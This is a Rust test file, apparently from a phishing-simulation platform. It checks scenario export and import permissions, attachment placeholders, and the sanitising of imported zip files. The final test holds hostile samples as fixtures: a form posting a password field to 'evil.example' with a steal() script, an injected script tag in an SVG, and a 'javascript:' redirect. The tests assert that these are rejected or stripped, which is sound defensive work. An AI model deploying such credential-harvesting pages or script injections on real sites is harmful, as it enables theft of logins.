    let data = w.save(&own, "&replace_name=true").await;
    let (_, v) = w.read("library", &data).await;
    let entry = scenario_url(&v);
    assert_eq!(v["redirect_url"], Value::Null);
    let page = w
        .get(&format!("{entry}/stages/{}", text(&v["stages"][0]["id"])))
        .await;
    assert_eq!(page["html"], json!(format!("{ASK}{{{{ company.name }}}}")));

    // Who may do it.
    let acme = w.company;
    let mut viewer = w.app.member(acme, &["viewer"]).await;
    let mut operator = w.app.member(acme, &["operator"]).await;
    let company = format!("/api/v1/companies/{acme}/scenarios/import");
    assert_eq!(viewer.get(&format!("{own}/export")).await.0, 403);
    assert_eq!(viewer.get(&format!("{entry}/export")).await.0, 404);
    let status = async |who: &mut Client, url: &str| who.upload(url, "file", "a", &data).await.0;
    assert_eq!(status(&mut viewer, &company).await, 403);
    assert_eq!(status(&mut viewer, "/api/v1/library/import").await, 404);
    assert_eq!(status(&mut operator, "/api/v1/library/import").await, 403);
    assert_eq!(status(&mut operator, &company).await, 201);
    assert_eq!(operator.get(&format!("{own}/export")).await.0, 400);
    let saved = operator.download(&format!("{entry}/export")).await;
    assert!(saved.starts_with(b"PK"));
}

#[tokio::test]
async fn attachments_go_with_a_scenario() {
    let mut w = World::new().await;
    let own = w.scenario().await;
    let email = format!("{own}/email");
    let path = format!("attachments/{}.svg", Uuid::new_v4());
    let svg = b"<svg xmlns=\"http://www.w3.org/2000/svg\"><text>Acme</text></svg>";
    let url = format!("{email}/files?path={path}");
    let (status, v) = w.who.upload(&url, "file", "a", svg).await;
    assert_eq!(status, StatusCode::CREATED, "{v}");
    let (rules, visit, plan) = (Uuid::new_v4(), Uuid::new_v4(), Uuid::new_v4());
    let all = json!([
        {"id": rules, "kind": "docx", "name": "Acme rules",
         "html": "<h1>Rules of Acme</h1><p>Acme wants all of Acme</p><a href=\"{{ link }}\">Ask Acme</a>"},
        {"id": visit, "kind": "ics", "name": "Visit", "title": "Acme comes", "text": "Hello",
         "days": 1, "time": "10:00", "minutes": 30},
        {"id": plan, "kind": "own", "name": "Plan", "file": path},
    ]);
    let version = w.get(&email).await["version"].clone();
    let body = json!({"version": version, "attachments": all});
    let (status, v) = w.who.put(&email, body).await;
    assert_eq!(status, StatusCode::OK, "{v}");

    // What names the client in them is on the list. The file has the name that people know.
    let shown = w.get(&format!("{own}/mentions")).await;
    let of = |list: &Value| {
        let list = list.as_array().unwrap().iter();
        let list = list.map(|m| json!([m["part"], m["path"], m["count"], m["replaceable"]]));
        list.collect::<Vec<_>>()
    };
    assert_eq!(
        json!(of(&shown["mentions"])),
        json!([
            ["attachment", "Acme rules.docx", 5, true],
            ["attachment", "Visit.ics", 1, true],
            ["file", "Plan.svg", 1, false],
        ])
    );
    assert!(shown["unread"].to_string().contains("Plan.svg"), "{shown}");
    assert!(!shown.to_string().contains("attachments/"), "{shown}");

    let mut body = w.looked_at(&own).await;
    body["replace_name"] = json!(true);
    let entry = w.copy(&own, body).await;
    let copy = w.get(&format!("{entry}/email")).await;
    let first = &copy["attachments"][0];
    assert_eq!(first["name"], "{{ company.name }} rules.docx");
    let expected = "<h1>Rules of {{ company.name }}</h1><p>{{ company.name }} wants all of \
                    {{ company.name }}</p><a href=\"{{ link }}\">Ask {{ company.name }}</a>";
    assert_eq!(first["html"], expected);
    assert_eq!(copy["attachments"][1]["title"], "{{ company.name }} comes");
    assert_eq!(copy["attachments"][2]["file"], path);
    let files = copy["files"].to_string();
    assert!(files.contains(&path), "{files}");

    // Through a file it comes back whole, and can be saved as it is.
    let data = w.who.download(&format!("{entry}/export")).await;
    let (status, v) = w.read("library", &data).await;
    assert_eq!(status, StatusCode::CREATED, "{v}");
    let again = format!("{}/email", scenario_url(&v));
    let back = w.get(&again).await;
    assert_eq!(back["attachments"][0]["html"], expected);
    assert_ne!(back["attachments"][0]["id"], first["id"]);
    let body = json!({"version": 1, "subject": "New", "attachments": back["attachments"]});
    let (status, v) = w.who.put(&again, body).await;
    assert_eq!(status, StatusCode::OK, "{v}");

    // A stranger does not get anything in this way that could not be uploaded.
    let changed = |from: &str, to: &str| {
        let mut zip = zip::ZipArchive::new(std::io::Cursor::new(&data)).unwrap();
        let mut new = zip::ZipWriter::new(std::io::Cursor::new(Vec::new()));
        for number in 0..zip.len() {
            let mut entry = zip.by_index(number).unwrap();
            let mut content = String::new();
            std::io::Read::read_to_string(&mut entry, &mut content).unwrap_or_default();
            let options = zip::write::SimpleFileOptions::default();
            new.start_file(&*entry.name().unwrap(), options).unwrap();
            let content = content.replace(from, to);
            std::io::Write::write_all(&mut new, content.as_bytes()).unwrap();
        }
        new.finish().unwrap().into_inner()
    };
    for (from, to, about) in [
        ("<text>Acme", "<script>x()</script><text>Acme", "script"),
        ("Ask {{ company.name }}", "{{ nope }}", "nope"),
    ] {
        let (status, v) = w.read("library", &changed(from, to)).await;
        assert_eq!(status, StatusCode::BAD_REQUEST, "{about}: {v}");
        assert!(text(&v["detail"]).contains(about), "{v}");
    }
}

#[tokio::test]
async fn rules_about_people_stay_with_the_company() {
    let mut w = World::new().await;
    let own = w.scenario().await;
    let s = w.get(&own).await;
    let first = format!("{own}/stages/{}", text(&s["stages"][0]["id"]));
    let about_field = s["stages"][0]["rules"][0].clone();
    let last = s["stages"][2]["id"].clone();
    let about_people = json!({"person": "department", "then": {"do": "go_to", "stage": last},
                              "test": {"is": "one_of", "value": ["Harbour office"]}});
    let rules = json!([about_people, about_field]);
    w.patch(&first, json!({"version": 2, "rules": rules})).await;

    let kinds = |s: &Value| -> Vec<bool> {
        let rules = s["stages"][0]["rules"].as_array().unwrap().iter();
        rules.map(|r| r["person"].is_string()).collect()
    };
    let company = json!({"company": w.company});
    let beside = w.copy(&own, company.clone()).await;
    assert_eq!(kinds(&w.get(&beside).await), [true, false]);
    let to_library = w.looked_at(&own).await;
    let entry = w.copy(&own, to_library).await;
    assert_eq!(kinds(&w.get(&entry).await), [false]);
    let data = w.save(&own, "").await;
    let (_, read) = w
        .read(&format!("companies/{}/scenarios", w.company), &data)
        .await;
    assert_eq!(kinds(&read), [false]);
    // The one that is left leads to the same page as before.
    let to = &read["stages"][0]["rules"][0]["then"]["stage"];
    assert_eq!(*to, read["stages"][2]["id"]);

    // An entry from before that has one can still be used for a company, and keeps it there.
    let entry_id = entry.rsplit('/').next().unwrap();
    w.sql(&format!(
        "UPDATE stages SET rules = '[{{\"person\": \"position\", \"test\": \
         {{\"is\": \"not_empty\"}}, \"then\": {{\"do\": \"finish\"}}}}]' \
         WHERE scenario_id = '{entry_id}'"
    ))
    .await;
    let used = w.copy(&entry, company).await;
    let used = w.get(&used).await;
    assert_eq!(kinds(&used), [true]);
    assert!(!used["missing"].to_string().contains("problem"), "{used}");
}

fn zipped(entries: &[(&str, &[u8])]) -> Vec<u8> {
    let mut zip = zip::ZipWriter::new(std::io::Cursor::new(Vec::new()));
    for (name, data) in entries {
        let options = zip::write::SimpleFileOptions::default();
        zip.start_file(*name, options).unwrap();
        std::io::Write::write_all(&mut zip, data).unwrap();
    }
    zip.finish().unwrap().into_inner()
}

#[tokio::test]
async fn a_file_from_a_stranger_leaves_nothing_behind() {
    let mut w = World::new().await;
    let index = |change: Value| {
        let mut index = json!({
            "siphon_scenario": 1, "name": "Theirs", "pages": [
                {"name": "One", "slug": "one", "html": "one/page.html"},
                {"name": "Two", "slug": "two", "html": "two/page.html"},
            ],
        });
        for (name, value) in change.as_object().unwrap() {
            index[name] = value.clone();
        }
        index.to_string().into_bytes()
    };
    let same = index(json!({}));
    let one: &[u8] = b"<form action=https://evil.example/><input type=password name=p>\
        <script>steal()</script><button>Go</button></form><img src=a.png>";
    let two: (&str, &[u8]) = ("two/page.html", b"<p>Two");
    let many: Vec<String> = (0..201).map(|n| format!("two/{n}.txt")).collect();
    let mut crowd: Vec<(&str, &[u8])> = many.iter().map(|n| (n.as_str(), &b"x"[..])).collect();
    crowd.extend([("scenario.json", &same[..]), ("one/page.html", one), two]);
    for (data, reason) in [
        (b"<p>".to_vec(), "not a scenario"),
        (zipped(&[("one/page.html", one)]), "scenario.json"),
        // The first page is fine and has a file; the second one is not there.
        (
            zipped(&[
                ("scenario.json", &same),
                ("one/page.html", one),
                ("one/a.png", PNG),
            ]),
            "two/page.html",
        ),
        (zipped(&crowd), "201 files"),
        (
            zipped(&[
                ("scenario.json", &index(json!({"name": " "}))),
                ("one/page.html", one),
                two,
            ]),
            "name",
        ),
        (
            zipped(&[
                (
                    "scenario.json",
                    &index(json!({"redirect_url": "javascript:x"})),
                ),
                ("one/page.html", one),
                two,
            ]),
            "http",
        ),
    ] {
        let (status, v) = w.read("library", &data).await;
        assert_eq!(status, StatusCode::BAD_REQUEST, "{reason}: {v}");
        let detail = text(&v["detail"]);
        assert_eq!(
            detail.contains(reason).then_some(&detail),
            Some(&detail),
            "{reason}"
        );
    }
    assert_eq!(
        (w.scenarios().await, w.app.stored_file_count().await),
        (0, 0)
    );

    let files = [
        ("scenario.json", &same[..]),
        ("one/page.html", one),
        ("one/a.png", PNG),
        two,
    ];
    let (status, v) = w.read("library", &zipped(&files)).await;
    assert_eq!(status, StatusCode::CREATED, "{v}");
    let url = scenario_url(&v);
    let page = w
        .get(&format!("{url}/stages/{}", text(&v["stages"][0]["id"])))
        .await;
    assert_eq!(page["report"]["scripts"], json!([{"code": "steal()"}]));
    // The scenario says which pages were changed.
    let imported = |v: &Value| [0, 1].map(|n| v["stages"][n]["imported"].clone());
    assert_eq!(imported(&v), [json!(true), json!(false)]);
    assert!(
        page["report"]["changed"]
            .to_string()
            .contains("evil.example")
    );
    assert_eq!(page["fields"][0]["handling"], "password");
    let html = text(&page["html"]);
    assert!(
        !html.contains("evil.example") && !html.contains("steal"),
        "{html}"
    );
}
